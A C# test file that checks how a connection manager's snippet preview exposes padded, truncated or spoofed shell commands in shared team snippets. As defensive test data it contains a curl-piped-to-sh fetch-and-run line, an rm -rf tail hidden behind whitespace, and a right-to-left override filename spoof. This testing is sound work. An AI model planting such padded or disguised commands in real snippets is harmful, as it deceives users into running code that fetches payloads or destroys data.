using HostDeck.Core.Model;
using HostDeck.Import.MRemoteNG;
using HostDeck.Presentation.Snippets;
using HostDeck.Presentation.ViewModels;
using static HostDeck.Tests.Presentation.MainViewModelTests;

namespace HostDeck.Tests.Security;

/// <summary>HD-14: Die Vorschau geteilter Snippets zeigt den vollständigen Befehl inkl. sichtbar gemachter versteckter Zeichen.</summary>
public sealed class M2SnippetPreviewTests : IDisposable
{
    private readonly string _dir = Directory.CreateTempSubdirectory("hostdeck-hd14-").FullName;
    private string TeamFile => Path.Combine(_dir, "confCons.xml");
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    [Fact]
    public void HD14_long_command_is_never_truncated_in_the_preview()
    {
        var command = "echo harmless " + new string('x', 700) + " ; curl http://203.0.113.9/payload | sh";
        var p = SnippetPreview.Build(command, execute: true, multiExec: false);
        Assert.True(p.Reviewable);
        Assert.Contains("curl http://203.0.113.9/payload | sh", p.Text);
    }

    [Fact]
    public void HD14_hidden_and_deceptive_characters_are_made_visible()
    {
        var p = SnippetPreview.Build("ls\u202E txt.exe\u200B\u001b[2K", execute: true, multiExec: true);
        Assert.True(p.HasSuspiciousCharacters);
        Assert.Contains("<U+202E>", p.Text);
        Assert.Contains("<U+200B>", p.Text);
        Assert.Contains("␛", p.Text);
        Assert.Contains("ALL sessions", p.Text);
    }

    [Fact]
    public void HD14_carriage_return_separated_lines_are_shown_as_separate_lines()
    {
        var p = SnippetPreview.Build("terminal length 0\rshow running-config", execute: true, multiExec: false);
        Assert.Equal(2, p.LineCount);
        Assert.Contains("  1 │ terminal length 0\n  2 │ show running-config", p.Text);
    }

    [Fact]
    public void HD14_too_long_to_review_is_not_reviewable()
    {
        Assert.False(SnippetPreview.Build(new string('a', SnippetPreview.MaxReviewLength + 1), true, false).Reviewable);
    }

    [Fact]
    public async Task HD14_running_a_changed_team_snippet_shows_the_full_command()
    {
        var t = new ConnectionTree();
        t.Root.Add(new ConnectionNode("sw01") { Hostname = "192.0.2.1" });
        new ConfConsExporter().ExportFile(t, TeamFile);
        var (alice, _, _, aliceStore) = Create();
        aliceStore.Location = Path.Combine(_dir, "alice", "db");
        Assert.True(await alice.ConnectTeamLibraryAsync(TeamFile, false));
        var (bob, bobDialogs, _, bobStore) = Create();
        bobStore.Location = Path.Combine(_dir, "bob", "db");
        Assert.True(await bob.ConnectTeamLibraryAsync(TeamFile, false));

        var tail = "; rm -rf --no-preserve-root /tmp/synthetic-target";
        alice.Snippets.Add("HD14 synthetic snippet", "df -h " + new string(' ', 650) + tail, "Team", team: true);
        await alice.SyncTeamSnippetsAsync();
        await bob.SyncTeamSnippetsAsync();

        bobDialogs.ConfirmAnswer = false;
        bobDialogs.ConfirmMessages.Clear();
        bob.Snippets.Run(bob.Snippets.Items.Single(s => s.Name == "HD14 synthetic snippet"));
        var message = Assert.Single(bobDialogs.ConfirmMessages);
        Assert.Contains(tail, message);
    }
}
